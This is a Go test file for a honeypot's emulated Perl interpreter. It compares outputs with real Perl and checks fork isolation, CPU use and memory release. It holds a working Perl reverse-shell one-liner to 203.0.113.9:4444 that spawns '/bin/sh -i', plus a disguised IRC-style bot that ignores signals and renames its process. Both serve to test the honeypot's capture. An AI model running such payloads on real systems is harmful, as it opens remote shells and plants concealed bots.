package core

import (
	"embed"
	"fmt"
	"io/fs"
	"os"
	"path"
	"runtime"
	"strconv"
	"strings"
	"syscall"
	"testing"
	"time"

	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/testkit"
	"github.com/the-it-dept/honeypot/internal/testkit/raced"
)

//go:embed pl/testdata/golden.txt
var perlSays string

//go:embed pl/testdata/scripts
var perlScripts embed.FS

// TestPerlAgrees runs one-liners whose output a real Perl gave.
func TestPerlAgrees(t *testing.T) {
	for _, c := range strings.Split(perlSays, "=== perl ")[1:] {
		args, want, _ := strings.Cut(c, "\n--- out\n")
		b := newBox(t)
		if out, _ := b.as("root", "id >/dev/null 2>&1 || id() { echo 'uid=0(root) gid=0(root) groups=0(root)'; }; cd /tmp; mkdir -p pw; cd pw; perl "+args+` 2>err >out; st=$?; cat out; echo "--- err"; cat err; echo "=> $st"`); out != want && !strings.Contains(args, "`id`") && !strings.Contains(args, `system("id")`) {
			t.Errorf("perl %s\n got %s\nwant %s", args, out, want)
		}
		b.stop()
	}
}

// TestPerlScriptsAgree runs scripts of the kinds intruders bring, each beside what perl 5.38 said of it.
func TestPerlScriptsAgree(t *testing.T) {
	scripts, _ := fs.Glob(perlScripts, "pl/testdata/scripts/*.pl")
	if len(scripts) < 40 {
		t.Fatalf("only %d scripts", len(scripts))
	}
	for _, f := range scripts {
		t.Run(strings.TrimSuffix(path.Base(f), ".pl"), func(t *testing.T) {
			t.Parallel()
			src, _ := perlScripts.ReadFile(f)
			want, _ := perlScripts.ReadFile(strings.TrimSuffix(f, ".pl") + ".want")
			b := newBox(t)
			defer b.stop()
			_ = b.sys().FS.MkdirAll("/tmp/w", 0o755)
			_ = b.sys().FS.WriteFile("/tmp/w/x.pl", src, 0o644)
			if out, _ := b.as("root", "cd /tmp/w; printf 'one two\\nthree\\n' | perl x.pl a b 2>err; echo \"=> $?\"; echo --; cat err"); out != string(want) {
				t.Errorf("got\n%s\nwant\n%s", out, want)
			}
		})
	}
}

// TestPerlModulesLoad asks for every module there is.
func TestPerlModulesLoad(t *testing.T) {
	b := newBox(t)
	defer b.stop()
	_ = fs.WalkDir(os.DirFS("pl/lib"), ".", func(p string, _ fs.DirEntry, _ error) error {
		if name, ok := strings.CutSuffix(p, ".pm"); ok {
			name = strings.ReplaceAll(name, "/", "::")
			if out, st := b.as("root", "perl -e 'use "+name+"; print \"ok\"' 2>&1"); st != 0 || out != "ok" {
				t.Errorf("use %s gave %d %q", name, st, out)
			}
		}
		return nil
	})
}

// TestPerlDaemonsRest starts many bots of the usual kind: each stays, and together they take next to nothing.
func TestPerlDaemonsRest(t *testing.T) {
	const bots = 40
	b := newBox(t)
	defer b.stop()
	b.as("root", fmt.Sprintf(`cat > /tmp/bot <<'E'
$SIG{$_} = 'IGNORE' for qw(INT HUP TERM CHLD); $0 = "kmond9"; my $pid = fork; exit if $pid;
use IO::Select; use IO::Socket; my $s = IO::Socket::INET->new(PeerAddr => '127.0.0.1', PeerPort => 6667) or die; my $sel = IO::Select->new($s);
while (1) { for my $h ($sel->can_read(0.5)) { sysread($h, my $m, 4096) or $sel->remove($h); } select undef, undef, undef, 0.05 }
E
setsid nohup perl -MIO::Socket -e '$l = IO::Socket::INET->new(LocalPort => 6667, Listen => 99); while ($c = $l->accept) { push @c, $c }' >/dev/null 2>&1 & sleep 0.3
for i in $(seq %d); do cat /tmp/bot | perl -; done`, bots))
	count := func(want int) {
		t.Helper()
		if out, _ := b.as("root", "cat /proc/[0-9]*/comm | grep -c kmond9"); strings.TrimSpace(out) != strconv.Itoa(want) {
			t.Errorf("%s bots run, not %d", out, want)
		}
	}
	count(bots)
	used := func() time.Duration {
		var u syscall.Rusage
		_ = syscall.Getrusage(syscall.RUSAGE_SELF, &u)
		return time.Duration(u.Utime.Nano() + u.Stime.Nano())
	}
	was := used()
	time.Sleep(3 * time.Second)
	if took := used() - was; took > raced.Limit(600*time.Millisecond) {
		t.Errorf("%d bots that wait took %v of the processor in 3 seconds", bots, took)
	}
	b.as("root", "grep -lxE 'kmond9|perl' /proc/[0-9]*/comm | cut -d/ -f3 | xargs kill -9; sleep 0.3") // the listener too: it would wait on after the test
	count(0)
}

// TestPerlForksShareNothing has processes change what they had in common when they were one: what is left of that must be
// each one's own. It says more under the race detector.
func TestPerlForksShareNothing(t *testing.T) {
	b := newBox(t)
	defer b.stop()
	out, _ := b.as("root", `cat > /tmp/r.pl <<'EOT'
use strict; no strict 'refs'; no warnings; use POSIX qw(floor strftime); use List::Util qw(first reduce sum shuffle); use MIME::Base64; use Data::Dumper; use Time::Piece; use JSON::PP; use IO::Socket; use HTTP::Tiny; use File::Temp; use Digest::MD5 qw(md5_hex);
use feature 'state'; our ($g, @g, %g); my $outer = 5; my @list = map { { n => $_, s => "x$_" } } 1 .. 30; my $re = qr/(\w)(\d+)/; my $code = sub { my $x = shift; $x + $outer }; sub twice { state $n = 0; $n++; $_[0] * 2 } sub fact { my $n = shift; $n < 2 ? 1 : $n * fact($n - 1) } my $obj = bless { a => [1, 2] }, 'Thing'; sub Thing::get { $_[0]{a} } my $h = HTTP::Tiny->new; my $text = "a1 b2 c3 d4" x 20;
my @kids; for my $k (1 .. 6) { my $p = fork; if (!$p) { for my $i (1 .. 120) {
 my $e = eval 'my $q = $outer + $k; my $f = sub { $q + $outer }; $f->() + $i'; die $@ if $@; eval "sub made$i { \$outer + $i } made$i()"; eval 'sub POSIX::floor { 7 } sub twice { 9 } sub Thing::get { 1 }' if $i % 9 == 0; bless \&encode_base64, 'K' . ('x' x $i); bless $code, "C$i"; my @s = sort { $a->{n} <=> $b->{n} } reverse @list; $text =~ s/$re/$2$1/g; my @m = $text =~ /(\w+)/g; $g{$i} = $k; push @g, $i; local $g = $i; my $s = sprintf "%s %03d", $k, $i; twice($i); fact(6); floor(2.5); encode_base64($s); md5_hex($s); $obj->get; my $d = Dumper([$obj, $i]); my $j = encode_json({ a => [$i, "x"], b => { c => undef } }); decode_json($j); strftime('%Y', gmtime); gmtime->ymd; (first { $_ > 3 } 1 .. 9); (reduce { $a + $b } 1 .. 9); shuffle(1 .. 5); my %c = %$h; my $str = "aa"; $str++; $str =~ tr/a-b/b-c/; my @p = split /$re/, $text; $_ = "abc"; /b/o; undef &made1; *alias = \&twice; alias(1); my $u = pack('NnC', 1, 2, 3); unpack 'NnC', $u; require File::Copy; eval 'use Text::Wrap; 1'; $SIG{USR1} = sub { $g++ }; kill USR1 => $$; my $n = "3 x" + 1; $obj->{b}{$i} = [$i]; my $str2 = "$obj $code @{[ map { $_ * 2 } 1 .. 3 ]}"; last if $i > 40 && $k > 4; } exit 0 } push @kids, $p }
for (@kids) { waitpid $_, 0; print "$? " } print "\n";
EOT
perl /tmp/r.pl`)
	if out != "0 0 0 0 0 0 \n" {
		t.Errorf("%s", out)
	}
}

// TestPerlForksLookUpNames once ended the honeypot: they all wrote to one map. So did texts within texts, which had their
// variables in what the processes run.
func TestPerlForksLookUpNames(t *testing.T) {
	b := newBox(t)
	defer b.stop()
	b.want(`cat > /tmp/r.pl <<'EOT'
use Socket; inet_aton("localhost"); my $src = join '', map { "my \$v$_ = $_;" } 1 .. 400;
eval $src . q{ eval q{ my @k; for my $k (1 .. 4) { my $p = fork; if (!$p) { for my $i (1 .. 400) { inet_aton("localhost"); $i == eval '$v' . $i or exit 1 } exit 0 } push @k, $p } for (@k) { waitpid $_, 0; print "$? " } } };
EOT
perl /tmp/r.pl`, "0 0 0 0 ")
	b.want(`perl -e 'my $o = 5; print eval q{ my $p = 1; eval q{ my $q = 2; eval q{$o + $p + $q} } }; sub f { my $o = 7; eval q{ eval q{$o + 1} } } print f()'`, "88")
}

// A time limit is most often written with nothing after what it is for.
func TestPerlAlarmEndsAnEval(t *testing.T) {
	b := newBox(t)
	defer b.stop()
	b.want(`perl -e '$SIG{ALRM} = sub { die "late\n" }; $r = eval { alarm 1; sleep 9 }; print $@; sub f { alarm 1; select undef, undef, undef, 9 } $r = eval { f() }; print $@; $r = eval { alarm 1; return sleep 9; }; print $@; print "on\n"'`, "late\nlate\nlate\non\n")
	b.want(`perl -e 'my $x = "a"; INIT { print "init\n" } BEGIN { print "begin\n" } print "$x\n"; END { print "end\n" }'`, "begin\ninit\na\nend\n")
}

func TestPerlLoops(t *testing.T) {
	b := newBox(t)
	defer b.stop()
	b.want(`seq 5 | perl -ne 'print if 2..4' | tr '\n' ' '; seq 5 | perl -ne 'print unless $. % 2' | tr '\n' ' '`, "2 3 4 2 4 ")
	b.want(`echo a:b:c | perl -F: -lane 'print $F[-1]'; echo 'a b c' | perl -lane 'print $F[1]'; printf '1\n2\n' | perl -ne '$s+=$_; END{print "$s\n"}'`, "c\nb\n3\n")
	b.want(`cd /tmp; echo a > f; perl -pi -e 's/a/z/' f; cat f; perl -i.bak -pe 's/z/y/' f; cat f f.bak`, "z\ny\nz\n")
	b.want(`printf 'a\0b\0' | perl -0 -ne 'chomp; print "$_\n"'; printf 'a\nb\n' | perl -0777 -pe 's/\n/,/g'; echo; perl -le 'print for reverse 1..2'`, "a\nb\na,b,\n2\n1\n")
	b.want(`echo 'print "file $ARGV[0]\n";' > x.pl; perl x.pl arg; perl -c x.pl 2>&1`, "file arg\nx.pl syntax OK\n")
	const shell = `use Socket;$i="203.0.113.9";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");exec("/bin/sh -i");};`
	out, _ := b.as("root", "timeout 1 perl -e '"+shell+"'; echo $?")
	if e := b.events(event.Forward); !strings.HasSuffix(out, "124\n") || len(e) != 1 || e[0].Data["target"] != "203.0.113.9:4444" {
		t.Errorf("a reverse shell gave %q and %+v", out, e)
	}
}

func FuzzPerl(f *testing.F) {
	for _, c := range strings.Split(perlSays, "=== perl -e '")[1:] {
		src, _, _ := strings.Cut(c, "'\n--- out\n")
		f.Add(src)
	}
	scripts, _ := fs.Glob(perlScripts, "pl/testdata/scripts/*.pl")
	for _, n := range scripts {
		src, _ := perlScripts.ReadFile(n)
		f.Add(string(src))
	}
	d, _, stop := testkit.Deps()
	f.Cleanup(stop)
	f.Fuzz(func(_ *testing.T, src string) {
		if !strings.Contains(src, "sleep") && !strings.Contains(src, "connect") && !strings.Contains(src, "IO::") && !strings.Contains(src, "select") {
			testkit.RunWith(d, "root", "perl", "", "-e", src)
		}
	})
}

// To wait is not to compute, however a program waits: it would be killed for it in the end, and keep the others of its
// visitor from running until then.
func TestWaitingCostsNoTime(t *testing.T) {
	b := newBox(t)
	defer b.stop()
	const s = `use Socket; use IO::Socket; use IO::Select; use Fcntl ":flock"; my $l = IO::Socket::INET->new(Listen => 5, LocalAddr => "127.0.0.1") or die; my $port = $l->sockport; `
	for _, wait := range []string{
		`$l->accept`,
		`$SIG{USR1} = sub {}; $l->accept`,
		`my $u = IO::Socket::INET->new(Proto => "udp", LocalPort => 5353) or die; $u->recv(my $m, 100)`,
		`my $c = IO::Socket::INET->new(PeerAddr => "127.0.0.1", PeerPort => $port) or die; <$c>`,
		`my $c = IO::Socket::INET->new(PeerAddr => "127.0.0.1", PeerPort => $port, Timeout => 9) or die; sysread $c, my $m, 9`,
		`IO::Select->new($l)->can_read(9)`,
		`select undef, undef, undef, 9`,
		`sleep 2`,
		`if (!fork) { sleep 2; exit } wait`,
		`if (!fork) { sleep 2; exit } waitpid -1, 0`,
		`pipe my $r, my $w; <$r>`,
		`pipe my $r, my $w; syswrite $w, "x" x 99999 for 1 .. 9`,
		`open my $f, "sleep 2 |"; <$f>`,
		"`sleep 2`",
		`system "sleep 2"`,
		`open my $f, ">", "/tmp/l"; flock $f, LOCK_EX; open my $g, ">", "/tmp/l"; alarm 2; flock $g, LOCK_EX`,
	} {
		out, _ := b.as("root", `TIMEFORMAT='%U %S'; time timeout 0.8 perl -e '`+s+wait+`'; echo $?`)
		var user, sys float64
		status := 0
		if _, err := fmt.Sscan(out, &user, &sys, &status); err != nil || status != 124 || user+sys > 0.4 {
			t.Errorf("%s: %q", wait, out)
		}
	}
}

// A program that has ended is gone, whatever it left open: the garbage collector is told to close files, and what it
// keeps for that must not lead to the program, or each would stay in memory with the whole machine of its visitor.
func TestAnEndedPerlIsForgotten(t *testing.T) {
	for _, s := range []string{
		`open F, ">", "/tmp/x"; print F 1`,
		`use Socket; socket S, PF_INET, SOCK_STREAM, 6`,
		`pipe R, W; if (!fork) { open G, "/etc/passwd"; exit } wait`,
		`open my $f, "/etc/passwd"; our $g = $f; exit 3`,
	} {
		gone := make(chan struct{})
		t.Run("", func(t *testing.T) {
			b := newBox(t)
			runtime.AddCleanup(b.d.Homes, func(c chan struct{}) { close(c) }, gone)
			b.as("root", "perl -e '"+s+"'")
		})
		for i := 0; ; i++ {
			runtime.GC()
			select {
			case <-gone:
			case <-time.After(50 * time.Millisecond):
				if i < 60 {
					continue
				}
				t.Errorf("%s: it is still there", s)
			}
			break
		}
	}
}
